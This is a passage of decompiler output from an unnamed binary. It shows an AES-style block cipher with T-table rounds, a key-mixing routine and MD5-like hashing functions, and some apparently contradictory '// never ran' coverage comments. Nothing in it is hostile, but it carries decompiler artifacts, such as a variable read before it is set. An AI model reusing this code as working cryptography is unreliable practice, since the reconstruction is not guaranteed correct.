  v50 = *(_DWORD *)((unsigned int)(unsigned __int8)(v37 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v34 >> 8) * 4 + (int)&dword_4415d0);
  v51 = v50 ^ *(_DWORD *)((v40 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v31 * 4 + (int)&dword_4419d0);
  v52 = v51 ^ *(_DWORD *)(a1 + 60);
  v53 = *(_DWORD *)((unsigned int)(unsigned __int8)(v52 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v49 >> 8) * 4 + (int)&dword_4415d0);
  v54 = v53 ^ *(_DWORD *)((v43 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v46 * 4 + (int)&dword_4419d0);
  v55 = v54 ^ *(_DWORD *)(a1 + 64);
  v56 = *(_DWORD *)((unsigned int)(unsigned __int8)(v52 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v43 >> 16) * 4 + (int)&dword_4411d0);
  v57 = v56 ^ *(_DWORD *)((v46 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v49 * 4 + (int)&dword_4419d0);
  v58 = v57 ^ *(_DWORD *)(a1 + 68);
  v59 = *(_DWORD *)((unsigned int)(unsigned __int8)(v46 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v43 >> 8) * 4 + (int)&dword_4415d0);
  v60 = v59 ^ *(_DWORD *)((v49 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v52 * 4 + (int)&dword_4419d0);
  v61 = v60 ^ *(_DWORD *)(a1 + 72);
  v62 = *(_DWORD *)((unsigned int)(unsigned __int8)(v49 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v46 >> 8) * 4 + (int)&dword_4415d0);
  v63 = v62 ^ *(_DWORD *)((v52 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v43 * 4 + (int)&dword_4419d0);
  v64 = v63 ^ *(_DWORD *)(a1 + 76);
  v65 = *(_DWORD *)((unsigned int)(unsigned __int8)(v64 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v61 >> 8) * 4 + (int)&dword_4415d0);
  v66 = v65 ^ *(_DWORD *)((v55 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v58 * 4 + (int)&dword_4419d0);
  v67 = v66 ^ *(_DWORD *)(a1 + 80);
  v68 = *(_DWORD *)((unsigned int)(unsigned __int8)(v64 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v55 >> 16) * 4 + (int)&dword_4411d0);
  v69 = v68 ^ *(_DWORD *)((v58 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v61 * 4 + (int)&dword_4419d0);
  v70 = v69 ^ *(_DWORD *)(a1 + 84);
  v71 = *(_DWORD *)((unsigned int)(unsigned __int8)(v58 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v55 >> 8) * 4 + (int)&dword_4415d0);
  v72 = v71 ^ *(_DWORD *)((v61 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v64 * 4 + (int)&dword_4419d0);
  v73 = v72 ^ *(_DWORD *)(a1 + 88);
  v74 = *(_DWORD *)((unsigned int)(unsigned __int8)(v61 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v58 >> 8) * 4 + (int)&dword_4415d0);
  v75 = v74 ^ *(_DWORD *)((v64 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v55 * 4 + (int)&dword_4419d0);
  v76 = v75 ^ *(_DWORD *)(a1 + 92);
  v77 = *(_DWORD *)((unsigned int)(unsigned __int8)(v76 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v73 >> 8) * 4 + (int)&dword_4415d0);
  v78 = v77 ^ *(_DWORD *)((v67 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v70 * 4 + (int)&dword_4419d0);
  v79 = v78 ^ *(_DWORD *)(a1 + 96);
  v80 = *(_DWORD *)((unsigned int)(unsigned __int8)(v76 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v67 >> 16) * 4 + (int)&dword_4411d0);
  v81 = v80 ^ *(_DWORD *)((v70 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v73 * 4 + (int)&dword_4419d0);
  v82 = v81 ^ *(_DWORD *)(a1 + 100);
  v83 = *(_DWORD *)((unsigned int)(unsigned __int8)(v70 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v67 >> 8) * 4 + (int)&dword_4415d0);
  v84 = v83 ^ *(_DWORD *)((v73 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v76 * 4 + (int)&dword_4419d0);
  v85 = v84 ^ *(_DWORD *)(a1 + 104);
  v86 = *(_DWORD *)((unsigned int)(unsigned __int8)(v73 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v70 >> 8) * 4 + (int)&dword_4415d0);
  v87 = v86 ^ *(_DWORD *)((v76 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v67 * 4 + (int)&dword_4419d0);
  v88 = v87 ^ *(_DWORD *)(a1 + 108);
  v89 = *(_DWORD *)((unsigned int)(unsigned __int8)(v88 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v85 >> 8) * 4 + (int)&dword_4415d0);
  v90 = v89 ^ *(_DWORD *)((v79 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v82 * 4 + (int)&dword_4419d0);
  v91 = v90 ^ *(_DWORD *)(a1 + 112);
  v92 = *(_DWORD *)((unsigned int)(unsigned __int8)(v88 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v79 >> 16) * 4 + (int)&dword_4411d0);
  v93 = v92 ^ *(_DWORD *)((v82 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v85 * 4 + (int)&dword_4419d0);
  v94 = v93 ^ *(_DWORD *)(a1 + 116);
  v95 = *(_DWORD *)((unsigned int)(unsigned __int8)(v82 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v79 >> 8) * 4 + (int)&dword_4415d0);
  v96 = v95 ^ *(_DWORD *)((v85 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v88 * 4 + (int)&dword_4419d0);
  v97 = v96 ^ *(_DWORD *)(a1 + 120);
  v98 = *(_DWORD *)((unsigned int)(unsigned __int8)(v85 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v82 >> 8) * 4 + (int)&dword_4415d0);
  v99 = v98 ^ *(_DWORD *)((v88 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v79 * 4 + (int)&dword_4419d0);
  v100 = v99 ^ *(_DWORD *)(a1 + 124);
  v101 = *(_DWORD *)((unsigned int)(unsigned __int8)(v100 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v97 >> 8) * 4 + (int)&dword_4415d0);
  v102 = v101 ^ *(_DWORD *)((v91 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v94 * 4 + (int)&dword_4419d0);
  v103 = v102 ^ *(_DWORD *)(a1 + 128);
  v104 = *(_DWORD *)((unsigned int)(unsigned __int8)(v100 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v91 >> 16) * 4 + (int)&dword_4411d0);
  v105 = v104 ^ *(_DWORD *)((v94 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v97 * 4 + (int)&dword_4419d0);
  v106 = v105 ^ *(_DWORD *)(a1 + 132);
  v107 = *(_DWORD *)((unsigned int)(unsigned __int8)(v94 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v91 >> 8) * 4 + (int)&dword_4415d0);
  v108 = v107 ^ *(_DWORD *)((v97 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v100 * 4 + (int)&dword_4419d0);
  v109 = v108 ^ *(_DWORD *)(a1 + 136);
  v110 = *(_DWORD *)((unsigned int)(unsigned __int8)(v97 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v94 >> 8) * 4 + (int)&dword_4415d0);
  v111 = v110 ^ *(_DWORD *)((v100 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v91 * 4 + (int)&dword_4419d0);
  v112 = v111 ^ *(_DWORD *)(a1 + 140);
  v113 = *(_DWORD *)((unsigned int)(unsigned __int8)(v112 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v109 >> 8) * 4 + (int)&dword_4415d0);
  v114 = v113 ^ *(_DWORD *)((v103 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v106 * 4 + (int)&dword_4419d0);
  v115 = v114 ^ *(_DWORD *)(a1 + 144);
  v116 = *(_DWORD *)((unsigned int)(unsigned __int8)(v112 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v103 >> 16) * 4 + (int)&dword_4411d0);
  v117 = v116 ^ *(_DWORD *)((v106 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v109 * 4 + (int)&dword_4419d0);
  v118 = v117 ^ *(_DWORD *)(a1 + 148);
  v119 = *(_DWORD *)((unsigned int)(unsigned __int8)(v106 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v103 >> 8) * 4 + (int)&dword_4415d0);
  v120 = v119 ^ *(_DWORD *)((v109 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v112 * 4 + (int)&dword_4419d0);
  v121 = v120 ^ *(_DWORD *)(a1 + 152);
  v122 = *(_DWORD *)((unsigned int)(unsigned __int8)(v109 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v106 >> 8) * 4 + (int)&dword_4415d0);
  v123 = v122 ^ *(_DWORD *)((v112 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v103 * 4 + (int)&dword_4419d0);
  v124 = v123 ^ *(_DWORD *)(a1 + 156);
  if (a2 >= 11) {
    // never ran
    v125 = *(_DWORD *)((unsigned int)(unsigned __int8)(v124 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v121 >> 8) * 4 + (int)&dword_4415d0);
    v126 = v125 ^ *(_DWORD *)((v115 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v118 * 4 + (int)&dword_4419d0);
    v127 = v126 ^ *(_DWORD *)(a1 + 160);
    v128 = *(_DWORD *)((unsigned int)(unsigned __int8)(v124 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v115 >> 16) * 4 + (int)&dword_4411d0);
    v129 = v128 ^ *(_DWORD *)((v118 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v121 * 4 + (int)&dword_4419d0);
    v130 = v129 ^ *(_DWORD *)(a1 + 164);
    v131 = *(_DWORD *)((unsigned int)(unsigned __int8)(v118 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v115 >> 8) * 4 + (int)&dword_4415d0);
    v132 = *(_DWORD *)((unsigned int)(unsigned __int8)(v121 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v118 >> 8) * 4 + (int)&dword_4415d0);
    v133 = v131 ^ *(_DWORD *)((v121 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v124 * 4 + (int)&dword_4419d0);
    v134 = v133 ^ *(_DWORD *)(a1 + 168);
    v135 = v132 ^ *(_DWORD *)((v124 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v115 * 4 + (int)&dword_4419d0);
    v136 = v135 ^ *(_DWORD *)(a1 + 172);
    v137 = *(_DWORD *)((unsigned int)(unsigned __int8)(v136 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v134 >> 8) * 4 + (int)&dword_4415d0);
    v138 = v137 ^ *(_DWORD *)((v127 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v130 * 4 + (int)&dword_4419d0);
    v115 = v138 ^ *(_DWORD *)(a1 + 176);
    v139 = *(_DWORD *)((unsigned int)(unsigned __int8)(v136 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v127 >> 16) * 4 + (int)&dword_4411d0);
    v140 = v139 ^ *(_DWORD *)((v130 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v134 * 4 + (int)&dword_4419d0);
    v118 = v140 ^ *(_DWORD *)(a1 + 180);
    v141 = *(_DWORD *)((unsigned int)(unsigned __int8)(v130 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v127 >> 8) * 4 + (int)&dword_4415d0);
    v142 = v141 ^ *(_DWORD *)((v134 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v136 * 4 + (int)&dword_4419d0);
    v121 = v142 ^ *(_DWORD *)(a1 + 184);
    v143 = *(_DWORD *)((unsigned int)(unsigned __int8)(v134 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v130 >> 8) * 4 + (int)&dword_4415d0);
    v144 = v143 ^ *(_DWORD *)((v136 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v127 * 4 + (int)&dword_4419d0);
    v124 = v144 ^ *(_DWORD *)(a1 + 188);
    if (a2 >= 13) {
      v145 = *(_DWORD *)((unsigned int)(unsigned __int8)(v124 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v121 >> 8) * 4 + (int)&dword_4415d0);
      v146 = v145 ^ *(_DWORD *)((v115 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v118 * 4 + (int)&dword_4419d0);
      v147 = v146 ^ *(_DWORD *)(a1 + 192);
      v148 = *(_DWORD *)((unsigned int)(unsigned __int8)(v124 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v115 >> 16) * 4 + (int)&dword_4411d0);
      v149 = v148 ^ *(_DWORD *)((v118 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v121 * 4 + (int)&dword_4419d0);
      v150 = v149 ^ *(_DWORD *)(a1 + 196);
      v151 = *(_DWORD *)((unsigned int)(unsigned __int8)(v118 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v115 >> 8) * 4 + (int)&dword_4415d0);
      v152 = *(_DWORD *)((unsigned int)(unsigned __int8)(v121 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v118 >> 8) * 4 + (int)&dword_4415d0);
      v153 = v151 ^ *(_DWORD *)((v121 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v124 * 4 + (int)&dword_4419d0);
      v154 = v153 ^ *(_DWORD *)(a1 + 200);
      v155 = v152 ^ *(_DWORD *)((v124 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v115 * 4 + (int)&dword_4419d0);
      v156 = v155 ^ *(_DWORD *)(a1 + 204);
      v157 = *(_DWORD *)((unsigned int)(unsigned __int8)(v156 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v154 >> 8) * 4 + (int)&dword_4415d0);
      v158 = v157 ^ *(_DWORD *)((v147 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v150 * 4 + (int)&dword_4419d0);
      v159 = *(_DWORD *)((unsigned int)(unsigned __int8)(v156 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v147 >> 16) * 4 + (int)&dword_4411d0);
      v160 = v159 ^ *(_DWORD *)((v150 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v154 * 4 + (int)&dword_4419d0);
      v161 = *(_DWORD *)((unsigned int)(unsigned __int8)(v150 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v147 >> 8) * 4 + (int)&dword_4415d0);
      v162 = v161 ^ *(_DWORD *)((v154 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v156 * 4 + (int)&dword_4419d0);
      v163 = *(_DWORD *)((unsigned int)(unsigned __int8)(v154 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v150 >> 8) * 4 + (int)&dword_4415d0);
      v164 = v163 ^ *(_DWORD *)((v156 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v147 * 4 + (int)&dword_4419d0);
      v118 = v160 ^ *(int *)(a1 + 212);
      v124 = v164 ^ *(int *)(a1 + 220);
      v121 = v162 ^ *(int *)(a1 + 216);
      v115 = v158 ^ *(int *)(a1 + 208);
    }
  }
  v165 = a1 + (a2 << 4);
  v166 = *(_DWORD *)((unsigned int)(unsigned __int8)(v124 >> 16) * 4 + (int)&byte_441dd0) & 0xff0000 ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v121 >> 8) * 4 + (int)&byte_441dd0) & 0xff00 ^ *(_DWORD *)((v115 >> 24) * 4 + (int)&byte_441dd0) & 0xff000000U;
  v167 = (int)v166 ^ *(_BYTE *)((unsigned int)(unsigned __int8)v118 * 4 + (int)&byte_441dd0) ^ *(int *)v165;
  *(_BYTE *)(a4 + 3) = (unsigned __int8)v167;
  *(_BYTE *)a4 = (unsigned __int8)((unsigned int)v167 >> 24);
  *(_BYTE *)(a4 + 1) = (unsigned __int8)((unsigned int)v167 >> 16);
  *(_BYTE *)(a4 + 2) = (unsigned __int8)((unsigned int)v167 >> 8);
  v168 = *(_DWORD *)((unsigned int)(unsigned __int8)(v115 >> 16) * 4 + (int)&byte_441dd0) & 0xff0000 ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v124 >> 8) * 4 + (int)&byte_441dd0) & 0xff00 ^ *(_DWORD *)((v118 >> 24) * 4 + (int)&byte_441dd0) & 0xff000000U;
  v169 = (int)v168 ^ *(_BYTE *)((unsigned int)(unsigned __int8)v121 * 4 + (int)&byte_441dd0) ^ *(int *)(v165 + 4);
  v170 = (unsigned __int8)v169;
  *(_BYTE *)(a4 + 7) = v170;
  v171 = (unsigned __int8)((unsigned int)v169 >> 24);
  *(_BYTE *)(a4 + 4) = v171;
  v172 = (unsigned __int8)((unsigned int)v169 >> 16);
  *(_BYTE *)(a4 + 5) = v172;
  v173 = (unsigned __int8)((unsigned int)v169 >> 8);
  *(_BYTE *)(a4 + 6) = v173;
  v174 = *(_DWORD *)((unsigned int)(unsigned __int8)(v118 >> 16) * 4 + (int)&byte_441dd0) & 0xff0000 ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v115 >> 8) * 4 + (int)&byte_441dd0) & 0xff00 ^ *(_DWORD *)((v121 >> 24) * 4 + (int)&byte_441dd0) & 0xff000000U;
  v175 = (int)v174 ^ *(_BYTE *)((unsigned int)(unsigned __int8)v124 * 4 + (int)&byte_441dd0) ^ *(int *)(v165 + 8);
  v176 = (unsigned __int8)v175;
  *(_BYTE *)(a4 + 11) = v176;
  v177 = (unsigned __int8)((unsigned int)v175 >> 24);
  *(_BYTE *)(a4 + 8) = v177;
  v178 = (unsigned __int8)((unsigned int)v175 >> 16);
  *(_BYTE *)(a4 + 9) = v178;
  v179 = (unsigned __int8)((unsigned int)v175 >> 8);
  *(_BYTE *)(a4 + 10) = v179;
  v180 = *(_DWORD *)((unsigned int)(unsigned __int8)(v121 >> 16) * 4 + (int)&byte_441dd0) & 0xff0000 ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v118 >> 8) * 4 + (int)&byte_441dd0) & 0xff00 ^ *(_DWORD *)((v124 >> 24) * 4 + (int)&byte_441dd0) & 0xff000000U;
  v181 = v180 ^ *(_BYTE *)((unsigned int)(unsigned __int8)v115 * 4 + (int)&byte_441dd0) ^ *(_DWORD *)(v165 + 12);
  v182 = (unsigned __int8)v181;
  *(_BYTE *)(a4 + 15) = v182;
  v183 = (unsigned __int8)(v181 >> 24);
  *(_BYTE *)(a4 + 12) = v183;
  v184 = (unsigned __int8)(v181 >> 16);
  *(_BYTE *)(a4 + 13) = v184;
  v185 = (int)(v181 >> 8);
  v186 = (unsigned __int8)(v181 >> 8);
  *(_BYTE *)(a4 + 14) = v186;
  return v185;
}


int __cdecl sub_4010fa(int a1, int a2)
{
  int v1;
  unsigned int v2;
  int v3;

  for (v1 = 0; v1 < 32; v1++) {
    // never ran
    *(_BYTE *)(v1 + a2) = (unsigned __int8)(32 - v1);
  }
  if (*(_BYTE *)a1 == 0) {
    // never ran
    return v1;
  }
  v2 = 0;
  while (true) {
    // never ran
    *(_BYTE *)(v2 + a2) ^= *(_BYTE *)a1;
    a1++;
    v3 = (int)((int)v2 + 3 & 0x8000000fU);
    if (v3 <= -1) {
      v3 = (v3 - 1 | 0xfffffff0U) + 1;
    }
    if (*(_BYTE *)a1 == 0) {
      break;
    }
    v2 = v3;
  }
  return v2 + a2;
}


int __cdecl sub_401104(int a1, int a2, unsigned int count)
{
  unsigned int v1;
  unsigned int v2;
  int v3;
  int v4;
  unsigned int index;
  unsigned __int8 v6;
  unsigned int index2;
  int v8;
  _BYTE var_44 [64];

  v1 = *(_DWORD *)a1;
  v2 = v1 + count * 8;
  if (v1 > v2) {
    // never ran
    (*(int *)(a1 + 4))++;
  }
  *(_DWORD *)a1 = v2;
  v3 = (int)(count >> 29);
  *(int *)(a1 + 4) += v3;
  if (count == 0) {
    // never ran
    return v3;
  }
  v4 = v1 >> 3 & 0x3f;
  for (index = 0; index < count; index++) {
    // never ran
    v6 = *(_BYTE *)(a2 + index);
    *(_BYTE *)(a1 + v4 + 24) = v6;
    v4++;
    if (v4 != 64) {
      v3 = (unsigned int)v3 & 0xffffff00U | (unsigned int)v6;
    }
    else {
      for (index2 = 0; index2 < 16; index2++) {
        v8 = (int)index2 * 4;
        *(int *)((int)var_44 + v8) = *(int *)(a1 + v8 + 24);
      }
      v3 = sub_40dc70(a1 + 8, var_44);
      v4 = 0;
    }
  }
  return v3;
}


int __cdecl sub_401140(int a1)
{
  __int64 v1;
  int v2;
  unsigned int v3;
  int v4;
  unsigned int index;
  int v6;
  int v7;
  unsigned __int8 v8;
  _BYTE var_44 [64];

  v1 = *(__int64 *)a1;
  v2 = (int)(v3 >> 3) & 0x3f;
  *(__int64 *)((int)var_44 + 0x38) = v1;
  v3 = (unsigned int)v1;
  if (v2 < 56) {
    // never ran
    v4 = 56;
  }
  else {
    // never ran
    v4 = 120;
  }
  sub_401104(a1,&byte_45a1b8, v4 - v2);
  for (index = 0; index < 14; index++) {
    // never ran
    v6 = (int)index * 4;
    *(int *)((int)var_44 + v6) = *(int *)(a1 + v6 + 24);
  }
  v7 = a1 + 8;
  sub_40dc70(v7, var_44);
  *(_BYTE *)(a1 + 88) = *(_BYTE *)v7;
  *(_BYTE *)(a1 + 89) = *(_BYTE *)(a1 + 9);
  *(_BYTE *)(a1 + 90) = *(_BYTE *)(a1 + 10);
  *(_BYTE *)(a1 + 91) = *(_BYTE *)(a1 + 11);
  *(_BYTE *)(a1 + 92) = *(_BYTE *)(a1 + 12);
  *(_BYTE *)(a1 + 93) = *(_BYTE *)(a1 + 13);
  *(_BYTE *)(a1 + 94) = *(_BYTE *)(a1 + 14);
  *(_BYTE *)(a1 + 95) = *(_BYTE *)(a1 + 15);
  *(_BYTE *)(a1 + 96) = *(_BYTE *)(a1 + 16);
  *(_BYTE *)(a1 + 97) = *(_BYTE *)(a1 + 17);
  *(_BYTE *)(a1 + 98) = *(_BYTE *)(a1 + 18);
  *(_BYTE *)(a1 + 99) = *(_BYTE *)(a1 + 19);
  *(_BYTE *)(a1 + 100) = *(_BYTE *)(a1 + 20);
  *(_BYTE *)(a1 + 101) = *(_BYTE *)(a1 + 21);
  *(_BYTE *)(a1 + 102) = *(_BYTE *)(a1 + 22);
  v8 = *(_BYTE *)(a1 + 23);
  *(_BYTE *)(a1 + 103) = v8;
  return v8;
}


int __cdecl sub_40dc70(int a1, int a2)
{
  int v1;
  unsigned int v2;
  int v3;
  unsigned int v4;
  unsigned int v5;
  int v6;
  unsigned int v7;
  int v8;
  unsigned int v9;
  int v10;
  unsigned int v11;
  unsigned int v12;
  int v13;
  int v14;
  unsigned int v15;
  unsigned int v16;
  int v17;
  int v18;
  unsigned int v19;
  int v20;
  int v21;
  unsigned int v22;
  int v23;
  unsigned int v24;
  int v25;
  unsigned int v26;
  unsigned int v27;
  int v28;
  int v29;
  unsigned int v30;
  int v31;
  int v32;
  int v33;
  unsigned int v34;
  int v35;
  int v36;
  unsigned int v37;
  unsigned int v38;
  int v39;
  unsigned int v40;
  int v41;
  unsigned int v42;
  int v43;
  unsigned int v44;
  int v45;
  int v46;
  unsigned int v47;
  unsigned int v48;
  int v49;
  unsigned int v50;
  int v51;
  unsigned int v52;
  int v53;
  int v54;
  unsigned int v55;
  unsigned int v56;
  unsigned int v57;
  int v58;
  unsigned int v59;
  int v60;
  unsigned int v61;
  int v62;
  int v63;
  unsigned int v64;
  unsigned int v65;
  unsigned int v66;
  int v67;
  unsigned int v68;
  unsigned int v69;
  unsigned int v70;
  unsigned int v71;
  int v72;
  unsigned int v73;
  unsigned int v74;
  int v75;
  unsigned int v76;
  int v77;
  unsigned int v78;
  int v79;
  unsigned int v80;
  unsigned int v81;
  int v82;
  unsigned int v83;
  unsigned int v84;
  int v85;
  unsigned int v86;
  unsigned int v87;
  unsigned int v88;
  int v89;
  int v90;
  unsigned int v91;
  unsigned int v92;
  unsigned int v93;
  unsigned int v94;
  int v95;
  unsigned int v96;
  unsigned int v97;
  int v98;
  unsigned int v99;
  unsigned int v100;
  unsigned int v101;
  int v102;
  int v103;
  unsigned int v104;
  int v105;
  unsigned int v106;
  int v107;
  unsigned int v108;
  int v109;
  unsigned int v110;
  int v111;
  unsigned int v112;
  unsigned int v113;
  unsigned int v114;
  unsigned int v115;
  int v116;
  unsigned int v117;
  int v118;
  int v119;
  unsigned int v120;
  unsigned int v121;
  int v122;
  unsigned int v123;
  int v124;
  int v125;
  unsigned int v126;
  unsigned int v127;
  int v128;
  unsigned int v129;
  int v130;
  unsigned int v131;
  unsigned int v132;
  int v133;
  int v134;
  unsigned int v135;
  unsigned int v136;
  int v137;
  int v138;
  unsigned int v139;
  unsigned int v140;
  unsigned int v141;
  int v142;
  unsigned int v143;
  unsigned int v144;
  int v145;
  unsigned int v146;
  int v147;
  unsigned int v148;
  unsigned int v149;
  int v150;
  unsigned int v151;
  int v152;
  int v153;
  unsigned int v154;
  unsigned int v155;
  int v156;
  unsigned int v157;
  int v158;
  unsigned int v159;
  unsigned int v160;
  int v161;
  unsigned int v162;
  int v163;
  unsigned int v164;
  int v165;
  unsigned int v166;
  unsigned int v167;
  unsigned int v168;
  int v169;
  unsigned int v170;
  unsigned int v171;
  unsigned int v172;
  int v173;
  unsigned int v174;
  unsigned int v175;
  unsigned int v176;
  int v177;
  int v178;
  unsigned int v179;
  unsigned int v180;
  unsigned int v181;
  int v182;
  int v183;

  v1 = *(int *)a1;
  v2 = *(_DWORD *)(a1 + 12);
  v3 = *(int *)a2;
  v4 = *(_DWORD *)(a1 + 8);
  v5 = *(_DWORD *)(a1 + 4);
  v6 = (int)v2 ^ (int)v5 & ((int)v4 ^ (int)v2);
